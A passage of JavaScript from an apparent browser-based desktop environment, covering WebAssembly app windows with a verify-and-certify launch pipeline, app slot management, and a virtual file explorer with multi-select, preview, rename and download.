      gpuBtn.onclick = () => {
        if (!s.gpuRenderer) { notify('WebGL2 unavailable — using CPU framebuffer', ''); return; }
        s.gpuEnabled = !s.gpuEnabled;
        syncGpuVis();
        notify(s.gpuEnabled ? '⚡ Switched to WebGL2 GPU HDR Engine' : 'Switched to Raw Verified CPU Framebuffer', 'ok');
      };

      const bindPointer = targetCv => {
        const track = ev => {
          const r = targetCv.getBoundingClientRect();
          s.mouse.x = Math.max(0, Math.min(s.w - 1, Math.floor((ev.clientX - r.left) * s.w / Math.max(1, r.width))));
          s.mouse.y = Math.max(0, Math.min(s.h - 1, Math.floor((ev.clientY - r.top) * s.h / Math.max(1, r.height))));
          s.mouse.down = (ev.buttons & 1) ? 1 : 0;
        };
        targetCv.onpointermove = track;
        targetCv.onpointerdown = ev => {
          focusWindow(winId);
          try { targetCv.setPointerCapture(ev.pointerId); } catch {}
          track(ev);
          if (sys() && sys().getAudioState().muted) { sys().setMuted(false); renderVolumeUi(); }
        };
        targetCv.onpointerup = targetCv.onpointercancel = track;
      };
      bindPointer(glCv);
      bindPointer(cv);

      const toggleCtrls = () => {
        const ov = $('desk-ctrl-ov-' + slotIdx), bd = $('desk-ctrl-body-' + slotIdx);
        if (!ov || !bd) return;
        ov.hidden = !ov.hidden;
        if (!ov.hidden) {
          const isJa = osSettings.lang === 'ja';
          bd.innerHTML =
            renderControlTableHtml(s.appId, s.source, meta ? meta.desc : '') +
            '<div class="wasm-ctrl-meta">' +
              '<div><b>' + (isJa ? '描画:' : 'Renderer:') + '</b> ' + (s.gpuEnabled && s.gpuRenderer ? ('Hardware WebGL2 (' + s.gpuModeLabel + ' + ACES HDR Bloom)') : ('CPU Verified ' + s.w + '×' + s.h)) + '</div>' +
              '<div><b>' + (isJa ? '音声:' : 'Audio:') + '</b> Studio Mastering Bus (44.1 kHz + Reverb + Limiter)</div>' +
              '<div><b>' + (isJa ? '証明:' : 'Cert:') + '</b> JOT-WASM-CERT/1 · WCET ' + (s.wcet ? s.wcet.toLocaleString('en') + ' cyc' : 'verified') + '</div>' +
            '</div>';
        }
      };
      win.bodyEl.querySelector('[data-act="controls"]').onclick = toggleCtrls;
      win.bodyEl.querySelector('[data-act="ctrl-close"]').onclick = toggleCtrls;
      win.bodyEl.querySelector('[data-act="source"]').onclick = () => {
        if (!s.source) return;
        const isBuiltin = WASM_BUILTIN.some(a => a.id === s.appId);
        if (isBuiltin) {
          openNotesWindow('/apps/app_os_' + s.appId + '.jots', s.source);
        } else {
          const fp = vfsWrite('/home/Apps/' + (s.unit || s.appId || 'app').replace(/[^a-zA-Z0-9_-]/g, '_') + '.jots', s.source);
          openNotesWindow(fp, s.source);
        }
      };
      win.bodyEl.querySelector('[data-act="restart"]').onclick = () => restartSlot(slotIdx);
      win.bodyEl.querySelector('[data-act="pause"]').onclick = () => togglePauseSlot(slotIdx);
      win.bodyEl.querySelector('[data-act="opt"]').onclick = () => optimizeSlotWithAi(slotIdx);
    }
    const ctrlBar = $('desk-ctrl-bar-' + slotIdx);
    if (ctrlBar) ctrlBar.innerHTML = renderControlBarHtml(s.appId, s.source, meta ? meta.desc : '');
    const cv = $('desk-cv-' + slotIdx);
    if (cv) {
      if (cv.width !== s.w || cv.height !== s.h) { cv.width = s.w; cv.height = s.h; }
      cv.classList.toggle('hd-canvas', s.abiVer >= 3);
      s.ctx = cv.getContext('2d');
      // Zero-copy ImageData directly backed by the verified Wasm linear memory (no per-frame 921 KB copy)
      s.img = (s.fbU8 && s.fbU8.buffer)
        ? new ImageData(new Uint8ClampedArray(s.fbU8.buffer, s.fbPtr, s.w * s.h * 4), s.w, s.h)
        : s.ctx.createImageData(s.w, s.h);
      s.zeroCopyImg = !!(s.fbU8 && s.fbU8.buffer);
    }
    s._metaEl = $('desk-win-meta-' + slotIdx);
    return win;
  }

  // Verified Wasm module cache keyed by exact .jots source (instant re-launch without re-running jotverify/jotc_wasm)
  const verifiedAppCache = new Map();

  async function loadSourceIntoSlot(slotIdx, source, meta = {}, preserveState = false, layout = {}) {
    const slot = slots[slotIdx];
    if (!slot || !askFn || !dk) return { ok: false, reason: 'desktop not initialized' };
    slot.loading = true;
    try {
      let adm = verifiedAppCache.get(source) || null;
      if (!adm) {
        const built = await askFn('build', { source }, 60000);
        if (!built.verify.ok) return { ok: false, gate: 1, reason: built.verify.reason, diagnostics: built.diagnostics };
        if (!built.compile.ok || !built.wasm) return { ok: false, gate: 2, reason: built.compile.reason, diagnostics: built.diagnostics };
        adm = await askFn('admit', { bytes: built.wasm, wcet: 0 }, 60000);
        if (!adm.cert || !adm.cert.ok) return { ok: false, gate: 3, reason: adm.cert ? adm.cert.reason : 'cert failed', diagnostics: adm.cert ? adm.cert.diagnostics : [] };
        if (!adm.abi || !adm.abi.ok || !adm.module) {
          const msg = adm.abi ? adm.abi.reason : 'ABI check failed';
          return { ok: false, gate: 4, reason: msg, diagnostics: [{ code: 'app.abi', line: 0, message: msg, counterexample: '' }] };
        }
        if (verifiedAppCache.size >= 16) verifiedAppCache.delete(verifiedAppCache.keys().next().value);
        verifiedAppCache.set(source, adm);
      }

      const prevState = preserveState && slot.stU8 ? slot.stU8.slice() : null;
      const inst = new WebAssembly.Instance(adm.module);
      const x = inst.exports;
      const isV2 = !!x['region.Audio'];
      const fbb = Number(x['region.Fb.bytes'] && x['region.Fb.bytes'].value) || 0;
      const isV3 = isV2 && fbb === 640 * 360 * 4;
      const abiVer = isV3 ? 3 : (isV2 ? 2 : 1);
      const w = isV3 ? 640 : (isV2 ? 256 : 128);
      const h = isV3 ? 360 : (isV2 ? 256 : 128);
      const fbPtr = Number(x['region.Fb'].value), stPtr = Number(x['region.State'].value);
      const auPtr = isV2 ? Number(x['region.Audio'].value) : 0;
      const stU8 = new Uint8Array(x.memory.buffer, stPtr, 65536);
      if (prevState && prevState.length === 65536) stU8.set(prevState);

      slot.mod = adm.module; slot.inst = inst; slot.fn = x.jot_entry;
      slot.abiVer = abiVer; slot.w = w; slot.h = h;
      slot.fbPtr = fbPtr; slot.stPtr = stPtr; slot.auPtr = auPtr;
      slot.fbU8 = new Uint8Array(x.memory.buffer, fbPtr, w * h * 4);
      slot.stU8 = stU8;
      slot.stU64 = new BigUint64Array(x.memory.buffer, stPtr, 8192);
      slot.sfxPrev = { score: 0, lives: 3, dmg: 0, sfx: 0, lasers: 0, rem: 40 };
      slot.auI32 = isV2 ? new Int32Array(x.memory.buffer, auPtr, 1024) : null;
      slot.source = source;
      slot.unit = (adm.cert && adm.cert.json && adm.cert.json.unit) || meta.unit || 'app';
      slot.label = meta.label || slot.unit;
      slot.icon = meta.icon || (slot.unit.includes('music') ? '♫' : '✦');
      slot.bgAudio = !!meta.bgAudio || slot.unit === 'app_os_music';
      slot.appId = meta.id || ('saved:' + slot.unit);
      slot.wcet = (adm.cert && adm.cert.json && Number(adm.cert.json.wcet_cycles)) || 0;
      slot.certDigest = (adm.cert && adm.cert.json && adm.cert.json.cert_digest) || '';
      slot.tick = preserveState ? slot.tick : 0n;
      slot.state = 1;

      mountWasmWindow(slotIdx, layout);
      const flags = 1 | ((slot.prio & 3) << 2) | ((slot.abiVer & 3) << 4) | (slotIdx === focusedSlot ? (1 << 6) : 0);
      dk.call(DCMD.SLOT_SET, slotIdx, flags, slot.budgetUs);

      if (!meta.builtin) {
        registerAppInLibrary({
          id: slot.appId, label: slot.label, icon: slot.icon, unit: slot.unit,
          source, abiVer: slot.abiVer, certDigest: slot.certDigest, wcet: slot.wcet,
          builtin: false, bgAudio: slot.bgAudio,
        });
      }
      renderMonitorWindow();
      renderRail();
      renderTaskStrip();
      return { ok: true, gate: 0, unit: slot.unit, abiVer: slot.abiVer, wcet: slot.wcet, certDigest: slot.certDigest };
    } finally {
      slot.loading = false;
    }
  }

  async function launchAppInSlot(slotIdx, appId, layout = {}) {
    if (!appId) { closeSlot(slotIdx); return { ok: true }; }
    const lib = appLibrary.get(appId);
    let src = lib ? lib.source : '';
    let meta = lib ? { ...lib } : WASM_BUILTIN.find(a => a.id === appId);
    if (!src) { src = await fetchBuiltinSource(appId); meta = appLibrary.get(appId); }
    notify('Verifying & launching ' + (meta.label || appId) + '…', 'active');
    const res = await loadSourceIntoSlot(slotIdx, src, meta, false, layout);
    if (res.ok) notify('🔒 ' + (meta.label || res.unit) + ' proven safe & running', 'ok');
    else notify('Blocked unsafe app: ' + res.reason, 'bad');
    return res;
  }

  function closeSlot(slotIdx) {
    const slot = slots[slotIdx];
    if (slot.gpuRenderer) { try { slot.gpuRenderer.destroy(); } catch {} slot.gpuRenderer = null; }
    slot.state = 0; slot.mod = null; slot.inst = null; slot.fn = null;
    slot.stU64 = null;
    slot.appId = ''; slot.unit = ''; slot.label = 'Empty'; slot.icon = '◇'; slot.source = '';
    slot.execUs = 0; slot.wcet = 0; slot.certDigest = '';
    if (dk) dk.call(DCMD.SLOT_SET, slotIdx, 0 | ((slot.prio & 3) << 2), slot.budgetUs);
    const w = windows.get('wasm-' + slotIdx);
    if (w) { w.el.remove(); windows.delete(w.id); }
    renderMonitorWindow(); renderRail(); renderTaskStrip();
    if (lastVaultInfo.verified) saveVault(true).catch(() => {});
  }

  function restartSlot(slotIdx) {
    const s = slots[slotIdx];
    if (!s || s.state === 0) return;
    if (s.stU8) s.stU8.fill(0);
    s.tick = 0n;
    if (s.state === 2) togglePauseSlot(slotIdx);
    notify('↺ Restarted ' + s.label, 'ok');
  }

  function togglePauseSlot(slotIdx) {
    const s = slots[slotIdx];
    if (!s || s.state === 0) return;
    s.state = s.state === 1 ? 2 : 1;
    const flags = s.state | ((s.prio & 3) << 2) | ((s.abiVer & 3) << 4) | (slotIdx === focusedSlot ? (1 << 6) : 0);
    if (dk) dk.call(DCMD.SLOT_SET, slotIdx, flags, s.budgetUs);
    const w = windows.get('wasm-' + slotIdx);
    if (w) {
      w.el.classList.toggle('paused-win', s.state === 2);
      const b = w.bodyEl.querySelector('[data-act="pause"]');
      if (b) b.innerHTML = s.state === 2 ? (icUi('play', 11) + '<span>Resume</span>') : (icUi('pause', 11) + '<span>Pause</span>');
      const ov = $('desk-pause-ov-' + slotIdx);
      if (ov) ov.hidden = s.state !== 2;
    }
    renderMonitorWindow();
  }

  function focusSlot(slotIdx) {
    focusedSlot = Math.max(0, Math.min(3, slotIdx));
    const s = slots[focusedSlot];
    if (dk && s) dk.call(DCMD.SLOT_SET, focusedSlot, s.state | ((s.prio & 3) << 2) | ((s.abiVer & 3) << 4) | (1 << 6), s.budgetUs);
  }

  async function openApp(appId, opts = {}) {
    if (appId === 'browser') return openBrowserWindow(opts.url || 'jot://home');
    if (appId === 'files') return openFilesWindow();
    if (appId === 'notes') return openNotesWindow(opts.path);
    if (appId === 'terminal') return openTerminalWindow();
    if (appId === 'ai') return openAiHubWindow(opts.tab || 'chat');
    if (appId === 'packages') return openAiHubWindow('packages');
    if (appId === 'monitor') return openMonitorWindow();
    if (appId === 'devices') return openDevicesWindow();
    if (appId === 'settings') return openSettingsWindow(opts.tab || settingsActiveTab);
    if (WASM_BUILTIN.some(a => a.id === appId)) installedPkgIds.add(appId);
    const already = slots.find(s => s.state > 0 && s.appId === appId);
    if (already) {
      const w = windows.get('wasm-' + already.idx);
      if (w) { w.minimized = false; w.el.hidden = false; focusWindow(w.id); return { ok: true, slot: already.idx }; }
    }
    const empty = slots.find(s => s.state === 0);
    return launchAppInSlot(empty ? empty.idx : 3, appId, opts);
  }

  // ---- 1. 3-Pane Files & System Explorer (/home Vault + /apps + /lib Read-Only Inspector) ----------------------
  async function loadSysLibManifest() {
    if (sysLibCache) return sysLibCache;
    const map = new Map();
    try {
      const r = await fetch('lib/manifest.json');
      if (r.ok) {
        const j = await r.json();
        for (const f of ((j && j.files) || [])) {
          const p = '/' + String(f.path || '').replace(/^\/+/, '');
          map.set(p, { bytes: Number(f.bytes) || 0, sha256: f.sha256 || '', fetchPath: f.path, content: null });
        }
      }
    } catch {}
    sysLibCache = map;
    return map;
  }

  function fileIconForName(name) {
    const n = String(name || '').toLowerCase();
    if (n.endsWith('.jots')) return '⚡';
    if (n.endsWith('.md')) return '📝';
    if (n.endsWith('.html') || n.endsWith('.htm')) return '🌐';
    if (n.endsWith('.json')) return '{}';
    return '▤';
  }

  function isReadOnlyPath(p) {
    return p.startsWith('/apps/') || p.startsWith('/lib/');
  }

  async function readAnyVfs(p) {
    const np = normPath(p, '/home');
    if (np.startsWith('/apps/')) {
      const base = np.slice('/apps/'.length);
      const meta = WASM_BUILTIN.find(a => ('app_os_' + a.id + '.jots') === base || a.id === base);
      if (!meta) return null;
      try { return await fetchBuiltinSource(meta.id); } catch { return null; }
    }
    if (np.startsWith('/lib/')) {
      const lm = await loadSysLibManifest();
      const entry = lm.get(np);
      if (!entry) return null;
      if (entry.content === null) {
        try {
          const r = await fetch(entry.fetchPath);
          if (r.ok) entry.content = await r.text();
        } catch {}
      }
      return entry.content;
    }
    return vfsRead(np);
  }

  async function runJotsFromPath(filePath, overrideSrc = null) {
    const src = overrideSrc !== null ? overrideSrc : await readAnyVfs(filePath);
    if (src === null) { notify('File not found: ' + filePath, 'bad'); return { ok: false, reason: 'not found' }; }
    const base = filePath.split('/').pop().replace(/\.jots$/i, '');
    const empty = slots.find(s => s.state === 0);
    const dst = empty ? empty.idx : 3;
    notify('🛡 Verifying & launching ' + base + '…', 'active');
    const r = await loadSourceIntoSlot(dst, src, { id: 'vfs:' + base, label: base, icon: '⚡', unit: base, builtin: false }, false);
    if (r.ok) notify('🔒 ' + r.unit + ' verified & running (ABI v' + r.abiVer + ')', 'ok');
    else notify('Blocked: ' + r.reason, 'bad');
    return r;
  }

  function attachMarqueeSelection(container, opts) {
    if (!container || container.dataset.marqueeWired) return;
    container.dataset.marqueeWired = '1';
    container.addEventListener('pointerdown', ev => {
      if (ev.button !== 0) return;
      if (opts.canStart && !opts.canStart(ev)) return;
      const additive = ev.ctrlKey || ev.metaKey || ev.shiftKey;
      const sx = ev.clientX, sy = ev.clientY;
      const baseSel = additive ? new Set(opts.getSelected()) : new Set();
      let box = null;
      let active = false;

      const updateBox = (cx, cy) => {
        const crect = container.getBoundingClientRect();
        const x1 = Math.min(sx, cx), y1 = Math.min(sy, cy);
        const x2 = Math.max(sx, cx), y2 = Math.max(sy, cy);
        if (box) {
          box.style.left = Math.round(x1 - crect.left + container.scrollLeft) + 'px';
          box.style.top = Math.round(y1 - crect.top + container.scrollTop) + 'px';
          box.style.width = Math.max(1, Math.round(x2 - x1)) + 'px';
          box.style.height = Math.max(1, Math.round(y2 - y1)) + 'px';
        }
        const hit = new Set(baseSel);
        const nodes = container.querySelectorAll(opts.itemSelector);
        for (const node of nodes) {
          const r = node.getBoundingClientRect();
          const overlap = !(r.right < x1 || r.left > x2 || r.bottom < y1 || r.top > y2);
          const id = node.dataset.path;
          if (!id) continue;
          if (overlap) hit.add(id);
          else if (!additive) hit.delete(id);
        }
        opts.onUpdate(hit);
      };

      const onMove = mv => {
        if (!active) {
          if (Math.hypot(mv.clientX - sx, mv.clientY - sy) < 5) return;
          active = true;
          document.body.classList.add('os-dragging');
          box = document.createElement('div');
          box.className = 'os-marquee';
          container.appendChild(box);
        }
        updateBox(mv.clientX, mv.clientY);
      };
      const onDone = () => {
        window.removeEventListener('pointermove', onMove);
        window.removeEventListener('pointerup', onDone);
        window.removeEventListener('pointercancel', onDone);
        if (box) box.remove();
        if (active) {
          document.body.classList.remove('os-dragging');
          lastMarqueeEndAt = Date.now();
          if (opts.onFinish) opts.onFinish();
        }
      };
      window.addEventListener('pointermove', onMove);
      window.addEventListener('pointerup', onDone);
      window.addEventListener('pointercancel', onDone);
    });
  }

  function openFilesWindow() {
    const win = createOrFocusWindow({ id: 'files', appId: 'files', kind: 'native', title: 'Files Explorer', icon: '◫', w: 820, h: 490, x: 36, y: 22 });
    if (!win.bodyEl.dataset.wired) {
      win.bodyEl.dataset.wired = '1';
      win.bodyEl.innerHTML =
        '<div class="app-toolbar">' +
          '<button type="button" class="ghost xs ic-btn" id="fl-up">' + icUi('arrow-up', 12) + '<span>Up</span></button>' +
          '<div id="fl-cwd" class="fl-crumbs"></div>' +
          '<input id="fl-filter" class="os-sel fl-filter" type="search" placeholder="Filter files…">' +
          '<button type="button" class="xs ic-btn" id="fl-new-txt">' + icUi('file-md', 12) + '<span>Note</span></button>' +
          '<button type="button" class="xs ic-btn" id="fl-new-jots">' + icUi('zap', 12) + '<span>.jots</span></button>' +
          '<button type="button" class="xs ic-btn" id="fl-new-dir">' + icUi('folder-plus', 12) + '<span>Folder</span></button>' +
          '<button type="button" class="primary xs ic-btn" id="fl-import">' + icUi('download', 12) + '<span>Import PC</span></button>' +
        '</div>' +
        '<div class="fl-split">' +
          '<aside class="fl-side" id="fl-dirs"></aside>' +
          '<div class="fl-list" id="fl-items"></div>' +
          '<aside class="fl-preview" id="fl-preview"></aside>' +
        '</div>' +
        '<div class="fl-foot dim" id="fl-foot">Click to preview · Double-click to open · Right-click for actions · Drop files from PC to import</div>';
      win.bodyEl.querySelector('#fl-up').onclick = () => {
        if (vfsCwd === '/apps' || vfsCwd === '/lib') vfsCwd = '/home';
        else {
          vfsCwd = normPath(vfsCwd + '/..', '/home') || '/home';
          if (vfsCwd === '/') vfsCwd = '/home';
        }
        filesSelectedPath = '';
        renderFilesWindow();
      };
      win.bodyEl.querySelector('#fl-filter').oninput = e => { filesFilter = e.target.value.trim().toLowerCase(); renderFilesWindow(); };
      win.bodyEl.querySelector('#fl-new-txt').onclick = () => {
        const dir = vfsCwd.startsWith('/home') ? vfsCwd : '/home/Documents';
        const p = vfsWrite(dir + '/Note_' + (Object.keys(vfs).length + 1) + '.md', '# New Note\n\n');
        filesSelectedPath = p;
        openNotesWindow(p);
      };
      win.bodyEl.querySelector('#fl-new-jots').onclick = () => {
        const dir = vfsCwd.startsWith('/home') ? vfsCwd : '/home/Apps';
        const idx = Object.keys(vfs).filter(k => k.endsWith('.jots')).length + 1;
        const unit = 'my_app_' + idx;
        const p = vfsWrite(dir + '/MyApp_' + idx + '.jots', JOTS_STARTER_TEMPLATE.replace(/hello_wave/g, unit));
        filesSelectedPath = p;
        openNotesWindow(p);
      };
      win.bodyEl.querySelector('#fl-new-dir').onclick = () => {
        const dir = vfsCwd.startsWith('/home') ? vfsCwd : '/home';
        vfsMkdir(dir + '/Folder_' + (vfsDirs().length + 1));
      };
      win.bodyEl.querySelector('#fl-import').onclick = () => importLocalFilesToVfs(vfsCwd.startsWith('/home') ? vfsCwd : '/home/Documents');
      const itemsEl = win.bodyEl.querySelector('#fl-items');
      if (itemsEl) {
        itemsEl.onclick = ev => {
          if (Date.now() - lastMarqueeEndAt < 180) return;
          if (ev.target === itemsEl) {
            filesSelectedSet.clear();
            filesSelectedPath = '';
            renderFilesWindow();
          }
        };
        attachMarqueeSelection(itemsEl, {
          itemSelector: '.fl-row[data-path]',
          canStart: ev => !ev.target.closest('button, input'),
          getSelected: () => filesSelectedSet,
          onUpdate: hit => {
            filesSelectedSet.clear();
            for (const p of hit) filesSelectedSet.add(p);
            filesSelectedPath = hit.size === 1 ? Array.from(hit)[0] : (filesSelectedPath && hit.has(filesSelectedPath) ? filesSelectedPath : (Array.from(hit)[0] || ''));
            itemsEl.querySelectorAll('.fl-row[data-path]').forEach(n => n.classList.toggle('sel', filesSelectedSet.has(n.dataset.path)));
          },
          onFinish: () => {
            renderFilesPreview(filesSelectedPath);
            updateFilesFooterCount();
          },
        });
      }
    }
    renderFilesWindow();
    return win;
  }

  function updateFilesFooterCount() {
    const ft = $('fl-foot');
    if (!ft) return;
    const base = ft.dataset.baseText || ft.textContent;
    ft.textContent = filesSelectedSet.size > 0
      ? (filesSelectedSet.size + ' selected · ' + base)
      : base;
  }

  async function renderFilesPreview(filePath) {
    const pv = $('fl-preview');
    if (!pv) return;
    if (filesSelectedSet.size > 1) {
      const paths = Array.from(filesSelectedSet);
      const writable = paths.filter(p => !isReadOnlyPath(p) && vfsRead(p) !== null);
      const filePaths = paths.filter(p => vfsRead(p) !== null || isReadOnlyPath(p));
      let totalBytes = 0;
      for (const p of paths) { const c = vfsRead(p); if (c !== null) totalBytes += c.length; }
      pv.innerHTML =
        '<div class="fl-pv-head">' +
          '<div class="fl-pv-title">' + icUi('layers', 16) + '<b></b></div>' +
          '<div class="dim xs-note" id="fl-pv-meta"></div>' +
        '</div>' +
        '<div class="fl-pv-actions" id="fl-pv-acts"></div>' +
        '<pre class="fl-pv-code" id="fl-pv-code"></pre>';
      pv.querySelector('.fl-pv-title b').textContent = paths.length + ' items selected';
      pv.querySelector('#fl-pv-meta').textContent = (totalBytes ? (totalBytes + ' B total · ') : '') + 'Drag to select · Ctrl/Shift+Click to adjust';
      pv.querySelector('#fl-pv-code').textContent = paths.map(p => '• ' + p).join('\n');
      const acts = pv.querySelector('#fl-pv-acts');
      const addB = (ic, lbl, cls, fn) => {
        const b = document.createElement('button');
        b.type = 'button'; b.className = cls + ' ic-btn';
        b.innerHTML = (ic ? icUi(ic, 12) : '') + '<span>' + lbl + '</span>';
        b.onclick = fn;
        acts.appendChild(b);
      };
      if (filePaths.length) {
        addB('edit', 'Open All (' + filePaths.length + ')', 'primary xs', async () => { for (const p of filePaths) await openNotesWindow(p); });
        addB('upload', 'Download (' + filePaths.length + ')', 'ghost xs', async () => {
          for (const p of filePaths) {
            const t = await readAnyVfs(p);
            if (t !== null && sys()) sys().downloadLocalFile(p.split('/').pop(), t);
          }
          notify('Downloaded ' + filePaths.length + ' file(s)', 'ok');
        });
      }
      if (writable.length) {
        addB('trash', 'Delete (' + writable.length + ')', 'ghost xs', () => {
          for (const p of writable) vfsDelete(p);
          filesSelectedSet.clear();
          filesSelectedPath = '';
          saveVault(true);
          renderFilesWindow();
          notify('Deleted ' + writable.length + ' file(s)', 'ok');
        });
      }
      return;
    }
    if (!filePath) {
      pv.innerHTML = '<div class="fl-pv-empty"><div class="fl-pv-glyph">' + icApp('files', 36) + '</div><b>No file selected</b><p class="dim xs-note">Click any file to inspect, or drag a box across files to multi-select.</p></div>';
      return;
    }
    const ro = isReadOnlyPath(filePath);
    const name = filePath.split('/').pop();
    const txt = await readAnyVfs(filePath);
    if (txt === null) {
      pv.innerHTML = '<div class="fl-pv-empty"><p class="dim xs-note">Unable to read ' + filePath + '</p></div>';
      return;
    }
    const lines = txt.split('\n').length;
    pv.innerHTML =
      '<div class="fl-pv-head">' +
        '<div class="fl-pv-title"><span class="fl-pv-ic"></span><b id="fl-pv-name"></b></div>' +
        '<div class="dim xs-note" id="fl-pv-meta"></div>' +
      '</div>' +
      '<div class="fl-pv-actions" id="fl-pv-acts"></div>' +
      '<div class="fl-pv-rename" id="fl-pv-ren" hidden><input id="fl-pv-ren-in" class="os-sel" type="text"><button type="button" class="primary xs" id="fl-pv-ren-ok">Save</button><button type="button" class="ghost xs" id="fl-pv-ren-no">Cancel</button></div>' +
      '<pre class="fl-pv-code" id="fl-pv-code"></pre>';
    pv.querySelector('.fl-pv-ic').innerHTML = icFile(name, 16);
    pv.querySelector('#fl-pv-name').textContent = name;
    pv.querySelector('#fl-pv-meta').textContent = filePath + ' · ' + txt.length + ' B · ' + lines + ' lines' + (ro ? ' · Read-Only System' : ' · SHA-256 Vault');
    pv.querySelector('#fl-pv-code').textContent = txt.slice(0, 3200) + (txt.length > 3200 ? '\n… (' + (txt.length - 3200) + ' more chars)' : '');

    const acts = pv.querySelector('#fl-pv-acts');
    const addBtn = (iconName, label, cls, fn) => {
      const b = document.createElement('button');
      b.type = 'button'; b.className = cls + ' ic-btn';
      b.innerHTML = (iconName ? icUi(iconName, 12) : '') + '<span>' + label + '</span>';
      b.onclick = fn;
      acts.appendChild(b);
    };
    addBtn('edit', 'Open in Editor', 'primary xs', () => openNotesWindow(filePath));
    if (name.toLowerCase().endsWith('.jots')) {
      addBtn('play', 'Verify & Run', 'good xs', () => runJotsFromPath(filePath, txt));
    }
    if (/\.(html?|md)$/i.test(name) && !ro) {
      addBtn('globe', 'Browser', 'xs', () => openBrowserWindow('jot://vfs' + filePath));
    }
    if (!ro) {
      addBtn('edit', 'Rename', 'ghost xs', () => {
        const box = pv.querySelector('#fl-pv-ren'), inp = pv.querySelector('#fl-pv-ren-in');
        box.hidden = false; inp.value = name; inp.focus(); inp.select();
      });
    }
    addBtn('upload', 'Download', 'ghost xs', () => { if (sys()) sys().downloadLocalFile(name, txt); notify('Downloaded ' + name, 'ok'); });
    if (!ro) {
      addBtn('trash', 'Delete', 'ghost xs', () => {
        vfsDelete(filePath);
        filesSelectedPath = '';
        saveVault(true);
        renderFilesWindow();
      });
    }
    const renBox = pv.querySelector('#fl-pv-ren'), renIn = pv.querySelector('#fl-pv-ren-in');
    pv.querySelector('#fl-pv-ren-no').onclick = () => { renBox.hidden = true; };
    pv.querySelector('#fl-pv-ren-ok').onclick = () => {
      const nn = renIn.value.trim().replace(/[\\/]/g, '');
      if (!nn || nn === name) { renBox.hidden = true; return; }
      const dir = filePath.slice(0, filePath.lastIndexOf('/')) || '/home';
      const np = normPath(dir + '/' + nn, '/home');
      vfsWrite(np, txt);
      vfsDelete(filePath);
      filesSelectedPath = np;
      saveVault(true);
      renBox.hidden = true;
      renderFilesWindow();
      notify('Renamed -> ' + nn, 'ok');
    };
  }

  async function renderFilesWindow() {
    const dirsEl = $('fl-dirs'), itemsEl = $('fl-items'), cwdEl = $('fl-cwd');
    if (!dirsEl || !itemsEl) return;
    if (cwdEl) {
      const segs = vfsCwd.split('/').filter(Boolean);
      let acc = '';
      cwdEl.replaceChildren(...segs.map((seg, i) => {
        acc += '/' + seg;
        const target = acc;
        const b = document.createElement('button');
        b.type = 'button'; b.className = 'fl-crumb' + (i === segs.length - 1 ? ' on' : '');
        b.textContent = (i > 0 ? '/ ' : '') + seg;
        b.onclick = () => { vfsCwd = target; filesSelectedPath = ''; filesSelectedSet.clear(); renderFilesWindow(); };
        return b;
      }));
    }
    const sideNodes = [];
    const mkHdr = txt => Object.assign(document.createElement('div'), { className: 'fl-side-hdr', textContent: txt });
    sideNodes.push(mkHdr('WORKSPACE (VAULT)'));
    for (const d of vfsDirs()) {
      const b = document.createElement('button');
      b.type = 'button';
      b.className = 'fl-dir-btn' + (d === vfsCwd ? ' on' : '');
      b.innerHTML = icUi('folder', 13) + '<span></span>';
      b.querySelector('span').textContent = d.replace(/^\/home\/?/, 'home/');
      b.onclick = () => { vfsCwd = d; filesSelectedPath = ''; filesSelectedSet.clear(); renderFilesWindow(); };
      sideNodes.push(b);
    }
    sideNodes.push(mkHdr('SYSTEM (READ-ONLY)'));
    for (const [d, ic, lbl] of [['/apps', 'package', '/apps (Built-in .jots)'], ['/lib', 'book', '/lib (Verified Stdlib)']]) {
      const b = document.createElement('button');
      b.type = 'button';
      b.className = 'fl-dir-btn' + (d === vfsCwd ? ' on' : '');
      b.innerHTML = icUi(ic, 13) + '<span></span>';
      b.querySelector('span').textContent = lbl;
      b.onclick = () => { vfsCwd = d; filesSelectedPath = ''; filesSelectedSet.clear(); renderFilesWindow(); };
      sideNodes.push(b);
    }
    dirsEl.replaceChildren(...sideNodes);

    const rows = [];
    const q = filesFilter;
    let fileList = [];
    let dirList = [];
    if (vfsCwd === '/apps') {
      fileList = WASM_BUILTIN.map(a => ({ name: 'app_os_' + a.id + '.jots', path: '/apps/app_os_' + a.id + '.jots', bytes: 0, tag: a.label }));
    } else if (vfsCwd === '/lib') {
      const lm = await loadSysLibManifest();
      fileList = Array.from(lm.entries()).sort((a, b) => a[0].localeCompare(b[0])).map(([p, m]) => ({ name: p.split('/').pop(), path: p, bytes: m.bytes, tag: 'stdlib' }));
    } else {
      const listed = vfsList(vfsCwd);
      dirList = listed.dirs;
      fileList = listed.files;
    }

    const visiblePaths = [];
    for (const d of dirList) {
      if (q && !d.toLowerCase().includes(q)) continue;
      const dirPath = normPath(vfsCwd + '/' + d, '/home');
      const rowIdx = visiblePaths.length;
      visiblePaths.push(dirPath);
      const row = document.createElement('div');
      row.className = 'fl-row' + (filesSelectedSet.has(dirPath) ? ' sel' : '');
      row.dataset.path = dirPath;
      row.dataset.kind = 'dir';
      row.innerHTML = '<span class="fl-row-l">' + icUi('folder', 15, 'ic-jots') + '<b></b></span><span class="dim">folder</span>';
      row.querySelector('b').textContent = d;
      row.onclick = ev => {
        if (Date.now() - lastMarqueeEndAt < 180) return;
        if (ev.ctrlKey || ev.metaKey) {
          if (filesSelectedSet.has(dirPath)) filesSelectedSet.delete(dirPath); else filesSelectedSet.add(dirPath);
          filesLastClickIdx = rowIdx;
          renderFilesWindow();
          return;
        }
        if (ev.shiftKey && filesLastClickIdx >= 0) {
          const [a, b] = [Math.min(filesLastClickIdx, rowIdx), Math.max(filesLastClickIdx, rowIdx)];
          for (let i = a; i <= b; i++) filesSelectedSet.add(visiblePaths[i]);
          renderFilesWindow();
          return;
        }
        vfsCwd = dirPath; filesSelectedPath = ''; filesSelectedSet.clear(); renderFilesWindow();
      };
      rows.push(row);
    }
    for (const f of fileList) {
      if (q && !f.name.toLowerCase().includes(q)) continue;
      const rowIdx = visiblePaths.length;
      visiblePaths.push(f.path);
      const row = document.createElement('div');
      row.className = 'fl-row' + ((filesSelectedSet.has(f.path) || filesSelectedPath === f.path) ? ' sel' : '');
      row.dataset.path = f.path;
      row.dataset.kind = 'file';
      const left = document.createElement('span');
      left.className = 'fl-row-l';
      left.innerHTML = icFile(f.name, 15) + '<span></span>';
      left.querySelector('span').textContent = f.name;
      const right = document.createElement('span');
      right.className = 'dim';
      right.textContent = f.bytes ? (f.bytes + ' B') : (f.tag || 'jots');
      row.append(left, right);
      row.onclick = ev => {
        if (Date.now() - lastMarqueeEndAt < 180) return;
        if (ev.ctrlKey || ev.metaKey) {
